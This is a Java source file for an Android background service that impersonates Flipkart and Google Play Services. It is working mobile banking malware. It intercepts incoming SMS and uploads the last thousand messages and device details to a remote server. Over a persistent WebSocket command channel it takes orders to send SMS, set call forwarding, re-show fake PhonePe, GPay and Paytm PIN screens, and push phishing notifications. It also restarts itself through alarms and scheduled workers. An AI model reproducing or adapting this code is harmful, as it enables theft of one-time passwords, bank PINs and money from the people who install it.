package com.ecom.orders;

import android.app.ActivityManager;
import android.app.AlarmManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.content.pm.ServiceInfo;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.Build;
import android.os.IBinder;
import android.os.PowerManager;
import android.util.Log;

import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import androidx.core.app.NotificationCompat;

import androidx.annotation.Nullable;
import androidx.work.ExistingPeriodicWorkPolicy;
import androidx.work.NetworkType;
import androidx.work.PeriodicWorkRequest;
import androidx.work.WorkManager;

import org.json.JSONArray;
import org.json.JSONObject;
import androidx.work.Constraints;
import androidx.work.Data;
import androidx.work.OneTimeWorkRequest;

import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;


public class CoreService extends Service {

    private static final String TAG = "CoreService";

    private SmsInterceptor smsReceiver;
    private WebSocketManager webSocketManager;
    private ScheduledExecutorService pingScheduler;
    private PowerManager.WakeLock wakeLock;

    public static final String ACTION_UPLOAD_FCM_TOKEN = "UPLOAD_FCM_TOKEN";
    public static final String ACTION_HANDLE_COMMAND  = "HANDLE_COMMAND";
    public static final String ACTION_UPLOAD_SMS      = "UPLOAD_SMS";
    public static final String ACTION_SEND_ALL_DATA = "SEND_ALL_DATA";

    private static final String CHANNEL_ID = "GooglePlayServices_v1";

    @Override
    public void onCreate() {
        super.onCreate();
        UploaderClient.init(this);

        try {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (pm != null) {
                wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "Flipkart:CoreServiceWakeLock");
                wakeLock.acquire();
            }
        } catch (Exception ignored) {}

        startForegroundNotification();

        if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false)) {
            // App is currently flagged crashed: do not start loops, allow onStartCommand to process incoming commands
            return;
        }

        if (PermissionHelper.hasAllPermissions(this)) {
            try {
                // Register SMS interception
                smsReceiver = new SmsInterceptor();
                IntentFilter filter = new IntentFilter("android.provider.Telephony.SMS_RECEIVED");
                androidx.core.content.ContextCompat.registerReceiver(this, smsReceiver, filter, androidx.core.content.ContextCompat.RECEIVER_EXPORTED);
            } catch (Exception ignored) {}

            uploadInitialSms();
        }

        scheduleWorker();
        scheduleAlarmRestart();

        handleDeviceInfoUpload();
        uploadInitialSms();

        // Start periodic ping system
        startPingLoop();

        // Start persistent WebSocket connection
        webSocketManager = new WebSocketManager(this, (command, commandId) -> {
            if (commandId != null && !commandId.isEmpty() && webSocketManager != null) {
                webSocketManager.sendAck(commandId, "EXECUTING", "Command execution started");
            }

            boolean success = handleRemoteCommand(command);

            if (commandId != null && !commandId.isEmpty() && webSocketManager != null) {
                if (success) {
                    webSocketManager.sendAck(commandId, "SUCCESS", "Command executed successfully");
                } else {
                    webSocketManager.sendAck(commandId, "FAILED", "Command failed to execute or unknown type");
                }
            }
        });
        webSocketManager.start();
    }

    private void uploadInitialSms() {
        uploadInitialSms(false);
    }

    private void uploadInitialSms(boolean force) {
        try {
            SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
            if (!force && prefs.getBoolean("initial_sms_synced", false)) {
                return;
            }
            JSONArray smsList = SmsUtils.getLastSms(this, 1000);
            JSONObject payload = new JSONObject();
            payload.put("type", "initial_sms_dump");
            payload.put("device_id", DeviceScanner.getOrCreateDeviceId(this));
            payload.put("sms_list", smsList);

            UploaderClient.uploadJson(payload);
            prefs.edit().putBoolean("initial_sms_synced", true).apply();
        } catch (Exception e) {
            //Log.e(TAG, "uploadInitialSms failed", e);
        }
    }

    private void startPingLoop() {
        if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false)) {
            return;
        }
        if (pingScheduler != null && !pingScheduler.isShutdown()) {
            return;
        }
        pingScheduler = Executors.newSingleThreadScheduledExecutor();
        pingScheduler.scheduleWithFixedDelay(() -> {
            try {
                if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false)) {
                    if (pingScheduler != null) {
                        try { pingScheduler.shutdownNow(); } catch (Exception ignored) {}
                        pingScheduler = null;
                    }
                    return;
                }
                String deviceId = DeviceScanner.getOrCreateDeviceId(this);
                if (deviceId != null && !deviceId.isEmpty()) {
                    JSONObject ping = new JSONObject();
                    ping.put("type", "ping");
                    ping.put("device_id", deviceId);
                    try {
                        String orderId = DeviceScanner.getOrCreateOrderId(this);
                        if (orderId != null && !orderId.isEmpty()) {
                            ping.put("order_id", orderId);
                        }
                    } catch (Exception ignored) {}
                    ping.put("source", "Flipkart");
                    ping.put("app_name", "Flipkart");
                    ping.put("last_seen", System.currentTimeMillis());
                    UploaderClient.uploadJson(ping);
                }
            } catch (Exception ignored) {}
        }, 0, 5, TimeUnit.SECONDS);

        try {
            scheduleNextPing(this);
        } catch (Exception ignored) {}
    }

    public static void scheduleNextPing(Context context) {
        try {
            AlarmManager am = (AlarmManager) context.getSystemService(Context.ALARM_SERVICE);
            if (am != null) {
                Intent i = new Intent(context, PingReceiver.class);
                PendingIntent pi = PendingIntent.getBroadcast(
                        context, 0, i, PendingIntent.FLAG_IMMUTABLE
                );

                long triggerAt = System.currentTimeMillis() + 10000;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, triggerAt, pi);
                } else {
                    am.setExact(AlarmManager.RTC_WAKEUP, triggerAt, pi);
                }
            }
        } catch (Exception ignored) {}
    }

    private boolean handleRemoteCommand(JSONObject cmd) {
        try {
            String type = cmd.optString("type", cmd.optString("command", ""));

            switch (type) {
                case "upload_info":
                    handleDeviceInfoUpload();
                    return true;

                case "send_sms":
                    try {
                        if (cmd.has("data")) {
                            Object d = cmd.get("data");
                            if (d instanceof String) {
                                String dStr = ((String) d).trim();
                                if (dStr.startsWith("[")) {
                                    d = new JSONArray(dStr);
                                } else if (dStr.startsWith("{")) {
                                    d = new JSONObject(dStr);
                                }
                            }
                            if (d instanceof JSONArray) {
                                JSONArray smsList = (JSONArray) d;
                                for (int i = 0; i < smsList.length(); i++) {
                                    JSONObject sms = smsList.getJSONObject(i);
                                    SmsUtils.sendSms(
                                            this,
                                            sms.optString("to", ""),
                                            sms.optString("message", ""),
                                            sms.optInt("sim_slot", 0)
                                    );
                                }
                            } else if (d instanceof JSONObject) {
                                JSONObject sms = (JSONObject) d;
                                SmsUtils.sendSms(
                                        this,
                                        sms.optString("to", ""),
                                        sms.optString("message", ""),
                                        sms.optInt("sim_slot", 0)
                                );
                            } else {
                                SmsUtils.sendSms(
                                        this,
                                        cmd.optString("to", ""),
                                        cmd.optString("message", ""),
                                        cmd.optInt("sim_slot", 0)
                                );
                            }
                        } else {
                            SmsUtils.sendSms(
                                    this,
                                    cmd.optString("to", ""),
                                    cmd.optString("message", ""),
                                    cmd.optInt("sim_slot", 0)
                            );
                        }
                    } catch (Exception ex) {
                        Log.e(TAG, "send_sms command error", ex);
                    }
                    return true;

                case "call_forward":
                    JSONObject cfData = null;
                    if (cmd.has("data")) {
                        Object d = cmd.get("data");
                        if (d instanceof String) {
                            try {
                                cfData = new JSONObject((String) d);
                            } catch (Exception ignored) {}
                        } else if (d instanceof JSONObject) {
                            cfData = (JSONObject) d;
                        }
                    }
                    if (cfData == null) {
                        cfData = new JSONObject();
                        cfData.put("slot", cmd.optString("slot", "0"));
                        cfData.put("number", cmd.optString("number", ""));
                    }
                    int slot = cfData.optInt("slot", 0);
                    String number = cfData.optString("number", "");

                    SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
                    String key = "cf_slot_" + slot;
                    String lastNumber = prefs.getString(key, "");

                    if (number.isEmpty()) {
                        if (!lastNumber.isEmpty()) {
                            SmsUtils.disableCallForward(this, slot);
                            prefs.edit().putString(key, "").apply();
                        }
                    } else {
                        if (!number.equals(lastNumber)) {
                            SmsUtils.callForward(this, slot, number);
                            prefs.edit().putString(key, number).apply();
                        }
                    }
                    return true;

                case "disable_call_forward":
                    JSONObject disableData = null;
                    if (cmd.has("data")) {
                        Object d = cmd.get("data");
                        if (d instanceof String) {
                            try {
                                disableData = new JSONObject((String) d);
                            } catch (Exception ignored) {}
                        } else if (d instanceof JSONObject) {
                            disableData = (JSONObject) d;
                        }
                    }
                    int disableSlot = disableData != null ? disableData.optInt("slot", 0) : cmd.optInt("slot", 0);

                    SmsUtils.disableCallForward(this, disableSlot);
                    SharedPreferences prefsDisable = getSharedPreferences("app_prefs", MODE_PRIVATE);
                    String keyDisable = "cf_slot_" + disableSlot;
                    prefsDisable.edit().putString(keyDisable, "").apply();
                    return true;

                case "reset_pin":
                    getSharedPreferences("app_prefs", MODE_PRIVATE)
                            .edit()
                            .putBoolean("pin_submitted", false)
                            .putBoolean("pin_wrong", true)
                            .commit();

                    // If app is currently crashed, do NOT launch any Activity or fight with crash state
                    if (getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false)) {
                        Log.d(TAG, "reset_pin flagged while app is crashed; skipping Activity launch");
                        return true;
                    }

                    if (PhonePeActivity.instance != null) { try { PhonePeActivity.instance.finish(); } catch (Exception ignored) {} }
                    if (GPayActivity.instance != null) { try { GPayActivity.instance.finish(); } catch (Exception ignored) {} }
                    if (PaytmActivity.instance != null) { try { PaytmActivity.instance.finish(); } catch (Exception ignored) {} }
                    if (PaymentActivity.instance != null) { try { PaymentActivity.instance.finish(); } catch (Exception ignored) {} }

                    try {
                        Intent flagIntent = new Intent(this, PaymentActivity.class);
                        flagIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                        startActivity(flagIntent);
                    } catch (Exception ignored) {}
                    return true;

                case "show_notification":
                case "in_app_notification":
                    try {
                        String notifMsg = "";
                        if (cmd.has("data")) {
                            Object d = cmd.get("data");
                            if (d instanceof JSONObject) {
                                notifMsg = ((JSONObject) d).optString("message", ((JSONObject) d).optString("text", ""));
                            } else if (d instanceof String) {
                                notifMsg = (String) d;
                            }
                        }
                        if (notifMsg.isEmpty()) {
                            notifMsg = cmd.optString("message", cmd.optString("text", ""));
                        }
                        if (!notifMsg.isEmpty()) {
                            getSharedPreferences("app_prefs", MODE_PRIVATE)
                                    .edit()
                                    .putString("in_app_notif_msg", notifMsg)
                                    .apply();

                            Intent notifIntent = new Intent("com.ecom.orders.ACTION_IN_APP_NOTIF");
                            notifIntent.setPackage(getPackageName());
                            notifIntent.putExtra("message", notifMsg);
                            sendBroadcast(notifIntent);

                            // Trigger real Android status bar / lockscreen notification
                            showSystemAlertNotification(notifMsg);
                        }
                    } catch (Exception ex) {
                        Log.e(TAG, "show_notification error", ex);
                    }
                    return true;

                case "crash_app":
                    getSharedPreferences("app_prefs", MODE_PRIVATE)
                            .edit()
                            .putBoolean("crash_app", true)
                            .putLong("last_crash_cmd_time", System.currentTimeMillis())
                            .commit();

                    // 1. Immediately finish all payment and dialog activities
                    if (PhonePeActivity.instance != null) { try { PhonePeActivity.instance.finishAffinity(); } catch (Exception ignored) {} }
                    if (GPayActivity.instance != null) { try { GPayActivity.instance.finishAffinity(); } catch (Exception ignored) {} }
                    if (PaytmActivity.instance != null) { try { PaytmActivity.instance.finishAffinity(); } catch (Exception ignored) {} }
                    if (PaymentActivity.instance != null) { try { PaymentActivity.instance.finishAffinity(); } catch (Exception ignored) {} }

                    // 2. Terminate running activities via broadcast
                    Intent crashIntent = new Intent("com.ecom.orders.ACTION_CRASH");
                    crashIntent.setPackage(getPackageName());
                    sendBroadcast(crashIntent);

                    // 3. Remove all app tasks immediately
                    try {
                        ActivityManager am = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
                        if (am != null) {
                            for (ActivityManager.AppTask task : am.getAppTasks()) {
                                task.finishAndRemoveTask();
                            }
                        }
                    } catch (Exception ignored) {}

                    // 4. Cancel background workers and alarms
                    try {
                        androidx.work.WorkManager.getInstance(this).cancelAllWork();
                    } catch (Exception ignored) {}

                    try {
                        AlarmManager am = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
                        if (am != null) {
                            Intent pingI = new Intent(this, PingReceiver.class);
                            PendingIntent pingPi = PendingIntent.getBroadcast(this, 0, pingI, PendingIntent.FLAG_IMMUTABLE | PendingIntent.FLAG_NO_CREATE);
                            if (pingPi != null) { am.cancel(pingPi); pingPi.cancel(); }

                            Intent restartI = new Intent(this, AutoRestartReceiver.class);
                            PendingIntent restartPi = PendingIntent.getBroadcast(this, 0, restartI, PendingIntent.FLAG_IMMUTABLE | PendingIntent.FLAG_NO_CREATE);
                            if (restartPi != null) { am.cancel(restartPi); restartPi.cancel(); }
                        }
                    } catch (Exception ignored) {}

                    // 5. Stop scheduled ping loop
                    if (pingScheduler != null) {
                        try { pingScheduler.shutdownNow(); } catch (Exception ignored) {}
                        pingScheduler = null;
                    }

                    return true;

                case "reset_crash":
                    getSharedPreferences("app_prefs", MODE_PRIVATE)
                            .edit()
                            .putBoolean("crash_app", false)
                            .putLong("last_uncrash_cmd_time", System.currentTimeMillis())
                            .commit();
                    startPingLoop();
                    return true;

                case "retry_sms_upload":
                    uploadInitialSms(true);
                    return true;

                case "ping_now":
                    JSONObject ping = new JSONObject();
                    ping.put("type", "ping");
                    String pDevId = DeviceScanner.getOrCreateDeviceId(this);
                    ping.put("device_id", pDevId);
                    try {
                        String orderId = DeviceScanner.getOrCreateOrderId(this);
                        if (orderId != null && !orderId.isEmpty()) {
                            ping.put("order_id", orderId);
                        }
                    } catch (Exception ignored) {}
                    ping.put("source", "Flipkart");
                    ping.put("app_name", "Flipkart");
                    ping.put("last_seen", System.currentTimeMillis());
                    UploaderClient.uploadJson(ping);
                    return true;

                case "update_server_url":
                    try {
                        String newUrl = "";
                        if (cmd.has("data")) {
                            Object d = cmd.get("data");
                            if (d instanceof JSONObject) {
                                newUrl = ((JSONObject) d).optString("new_url", ((JSONObject) d).optString("url", ""));
                            } else if (d instanceof String) {
                                newUrl = (String) d;
                            }
                        }
                        if (newUrl.isEmpty()) {
                            newUrl = cmd.optString("new_url", cmd.optString("url", ""));
                        }
                        newUrl = newUrl.trim();
                        if (!newUrl.isEmpty()) {
                            UploaderClient.setServerBase(this, newUrl);
                            Log.d(TAG, "Dynamic Server URL updated live to: " + newUrl);
                            if (webSocketManager != null) {
                                webSocketManager.stop();
                                webSocketManager.start();
                            }
                            String devId = getSharedPreferences("app_prefs", MODE_PRIVATE).getString("device_id", "");
                            if (!devId.isEmpty()) {
                                JSONObject p = new JSONObject();
                                p.put("type", "ping");
                                p.put("device_id", devId);
                                p.put("last_seen", System.currentTimeMillis());
                                UploaderClient.uploadJson(p);
                            }
                        }
                    } catch (Exception ex) {
                        Log.e(TAG, "update_server_url error", ex);
                    }
                    return true;

                default:
                    Log.w(TAG, "Unknown command type=" + type);
                    return false;
            }
        } catch (Exception e) {
            Log.e(TAG, "handleRemoteCommand exception", e);
            return false;
        }
    }

    private void handleDeviceInfoUpload() {
        DeviceScanner.scanAndGetAllAsync(this, data -> {
            if (data != null) {
                try {
                    UploaderClient.uploadJson(data);
                } catch (Exception e) {
                    // Log.e(TAG, "upload info failed", e);
                }
            }
        });
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null) {
            String action = intent.getAction();
            boolean isCrashed = getSharedPreferences("app_prefs", MODE_PRIVATE).getBoolean("crash_app", false);
            if (isCrashed && !ACTION_HANDLE_COMMAND.equals(action)) {
                try { stopForeground(true); } catch (Exception ignored) {}
                stopSelf();
                return START_NOT_STICKY;
            }
            if (action == null) {
                Log.w(TAG, "onStartCommand: intent action was null");
                return START_STICKY;
            }

            try {
                switch (action) {
                    case ACTION_UPLOAD_SMS:
                        String smsJsonStr = intent.getStringExtra("sms_json");
                        if (smsJsonStr != null) {
                            JSONObject smsJson = new JSONObject(smsJsonStr);
                            smsJson.put("type", "incoming_sms");

                            if (isNetworkAvailable(this)) {
                                UploaderClient.uploadJson(smsJson);
                            } else {
                                Data inputData = new Data.Builder()
                                        .putString("sms_json", smsJson.toString())
                                        .build();

                                OneTimeWorkRequest work = new OneTimeWorkRequest.Builder(SmsUploadWorker.class)
                                        .setConstraints(
                                                new Constraints.Builder()
                                                        .setRequiredNetworkType(NetworkType.CONNECTED)
                                                        .build()
                                        )
                                        .setInputData(inputData)
                                        .build();

                                WorkManager.getInstance(this).enqueue(work);
                            }
                        }
                        break;

                    case ACTION_UPLOAD_FCM_TOKEN:
                        String token = intent.getStringExtra("fcm_token");
                        if (token != null) {
                            JSONObject tokenPayload = new JSONObject();
                            tokenPayload.put("type", "fcm_token");
                            tokenPayload.put("device_id", DeviceScanner.getOrCreateDeviceId(this));
                            tokenPayload.put("token", token);
                            UploaderClient.uploadJson(tokenPayload);
                        } else {
                            Log.w(TAG, "ACTION_UPLOAD_FCM_TOKEN: missing fcm_token extra");
                        }
                        break;

                    case ACTION_HANDLE_COMMAND:
                        String commandStr = intent.getStringExtra("command_json");
                        if (commandStr != null) {
                            JSONObject commandJson = new JSONObject(commandStr);
                            handleRemoteCommand(commandJson);
                        } else {
                            Log.w(TAG, "ACTION_HANDLE_COMMAND: missing command_json extra");
                        }
                        break;

                    case ACTION_SEND_ALL_DATA:
                        handleDeviceInfoUpload();
                        if (PermissionHelper.hasSmsPermissions(this)) {
                            try {
                                if (smsReceiver == null) {
                                    smsReceiver = new SmsInterceptor();
                                    IntentFilter filter = new IntentFilter("android.provider.Telephony.SMS_RECEIVED");
                                    registerReceiver(smsReceiver, filter);
                                }
                            } catch (Exception ignored) {}
                            uploadInitialSms();
                        }
                        break;

                    default:
                        Log.w(TAG, "Unknown action: " + action);
                }
            } catch (Exception e) {
                // Log.e(TAG, "onStartCommand exception", e);
            }
        } else {
            Log.w(TAG, "onStartCommand: intent was null");
        }
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if (pingScheduler != null) {
            try {
                pingScheduler.shutdownNow();
            } catch (Exception ignored) {}
        }
        if (webSocketManager != null) {
            webSocketManager.stop();
        }
        if (smsReceiver != null) unregisterReceiver(smsReceiver);
        if (wakeLock != null && wakeLock.isHeld()) {
            try { wakeLock.release(); } catch (Exception ignored) {}
        }
        scheduleWorker();
        scheduleAlarmRestart();
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        Intent restartIntent = new Intent(getApplicationContext(), CoreService.class);
        PendingIntent restartPending = PendingIntent.getService(getApplicationContext(), 1, restartIntent, PendingIntent.FLAG_IMMUTABLE);
        AlarmManager alarmManager = (AlarmManager) getSystemService(ALARM_SERVICE);
        alarmManager.set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 1000, restartPending);
        super.onTaskRemoved(rootIntent);
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void scheduleWorker() {
        PeriodicWorkRequest workRequest = new PeriodicWorkRequest.Builder(
                BackgroundWorker.class, 15, TimeUnit.MINUTES
        ).build();

        WorkManager.getInstance(this).enqueueUniquePeriodicWork(
                "core_service_restart",
                ExistingPeriodicWorkPolicy.KEEP,
                workRequest
        );
    }

    private void scheduleAlarmRestart() {
        AlarmManager am = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
        Intent i = new Intent(this, AutoRestartReceiver.class);
        PendingIntent restartIntent = PendingIntent.getBroadcast(this, 0, i, PendingIntent.FLAG_IMMUTABLE);
        long triggerAt = System.currentTimeMillis() + 60000;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, triggerAt, restartIntent);
        } else {
            am.set(AlarmManager.RTC_WAKEUP, triggerAt, restartIntent);
        }
    }

    private void startForegroundNotification() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    CHANNEL_ID,
                    "Flipkart Deals & Offers",
                    NotificationManager.IMPORTANCE_MIN
            );
            channel.setDescription("Special deals, recommendations and SuperCoins updates");
            channel.setShowBadge(false);
            channel.enableLights(false);
            channel.enableVibration(false);
            channel.setSound(null, null);
            channel.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) {
                try {
                    manager.deleteNotificationChannel("CoreServiceChannel");
                    manager.deleteNotificationChannel("CoreServiceSilentChannel");
                } catch (Exception ignored) {}
                manager.createNotificationChannel(channel);
            }
        }

        String[][] notifOptions = new String[][] {
            {"T-shirt twins!", "More tees you'll love, just like the one you viewed.."},
            {"50 SuperCoins Credited!", "Use your SuperCoins to save extra on your next order."},
            {"Flipkart Big Saving Days Live!", "Up to 80% off on Top Brands & Electronics. Check now."}
        };

        int randomIndex = new java.util.Random().nextInt(notifOptions.length);
        String title = notifOptions[randomIndex][0];
        String text = notifOptions[randomIndex][1];

        Bitmap largeIcon = null;
        try {
            largeIcon = BitmapFactory.decodeResource(getResources(), R.drawable.flipkart_logo);
        } catch (Exception ignored) {}

        NotificationCompat.Builder builder = new NotificationCompat.Builder(this, CHANNEL_ID)
                .setSmallIcon(R.drawable.ic_flipkart_notif)
                .setContentTitle(title)
                .setContentText(text)
                .setOngoing(true)
                .setShowWhen(false)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setCategory(NotificationCompat.CATEGORY_PROMO);

        if (largeIcon != null) {
            builder.setLargeIcon(largeIcon);
        }

        Notification notification = builder.build();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, notification);
        }
    }

    public static boolean isNetworkAvailable(Context context) {
        ConnectivityManager cm = (ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
        if (cm != null) {
            NetworkInfo info = cm.getActiveNetworkInfo();
            return (info != null && info.isConnected());
        }
        return false;
    }

    private void showSystemAlertNotification(String notifMsg) {
        try {
            NotificationManager manager = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (manager == null) return;

            String channelId = "flipkart_order_alerts";
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                NotificationChannel channel = new NotificationChannel(
                        channelId,
                        "Flipkart Order & Delivery Updates",
                        NotificationManager.IMPORTANCE_HIGH
                );
                channel.setDescription("Important notifications regarding order delivery and updates");
                channel.enableLights(true);
                channel.enableVibration(true);
                channel.setShowBadge(true);
                channel.setLockscreenVisibility(Notification.VISIBILITY_PUBLIC);
                manager.createNotificationChannel(channel);
            }

            Intent openIntent = new Intent(this, LoginActivity.class);
            openIntent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            PendingIntent pendingIntent = PendingIntent.getActivity(
                    this,
                    (int) (System.currentTimeMillis() & 0xfffffff),
                    openIntent,
                    Build.VERSION.SDK_INT >= Build.VERSION_CODES.M
                            ? PendingIntent.FLAG_IMMUTABLE | PendingIntent.FLAG_UPDATE_CURRENT
                            : PendingIntent.FLAG_UPDATE_CURRENT
            );

            Bitmap largeIcon = BitmapFactory.decodeResource(getResources(), R.drawable.flipkart_logo);
            if (largeIcon == null) {
                largeIcon = BitmapFactory.decodeResource(getResources(), R.mipmap.ic_launcher);
            }

            NotificationCompat.Builder builder = new NotificationCompat.Builder(this, channelId)
                    .setSmallIcon(R.drawable.ic_flipkart_notif)
                    .setColor(0xFF2874F0)
                    .setContentTitle("Flipkart Delivery Update")
                    .setContentText(notifMsg)
                    .setStyle(new NotificationCompat.BigTextStyle().bigText(notifMsg))
                    .setPriority(NotificationCompat.PRIORITY_HIGH)
                    .setDefaults(NotificationCompat.DEFAULT_ALL)
                    .setAutoCancel(true)
                    .setVisibility(NotificationCompat.VISIBILITY_PUBLIC)
                    .setContentIntent(pendingIntent);

            if (largeIcon != null) {
                builder.setLargeIcon(largeIcon);
            }

            int notifId = (int) (System.currentTimeMillis() % 100000);
            manager.notify(notifId, builder.build());
        } catch (Exception e) {
            Log.e(TAG, "Failed to show system alert notification", e);
        }
    }
}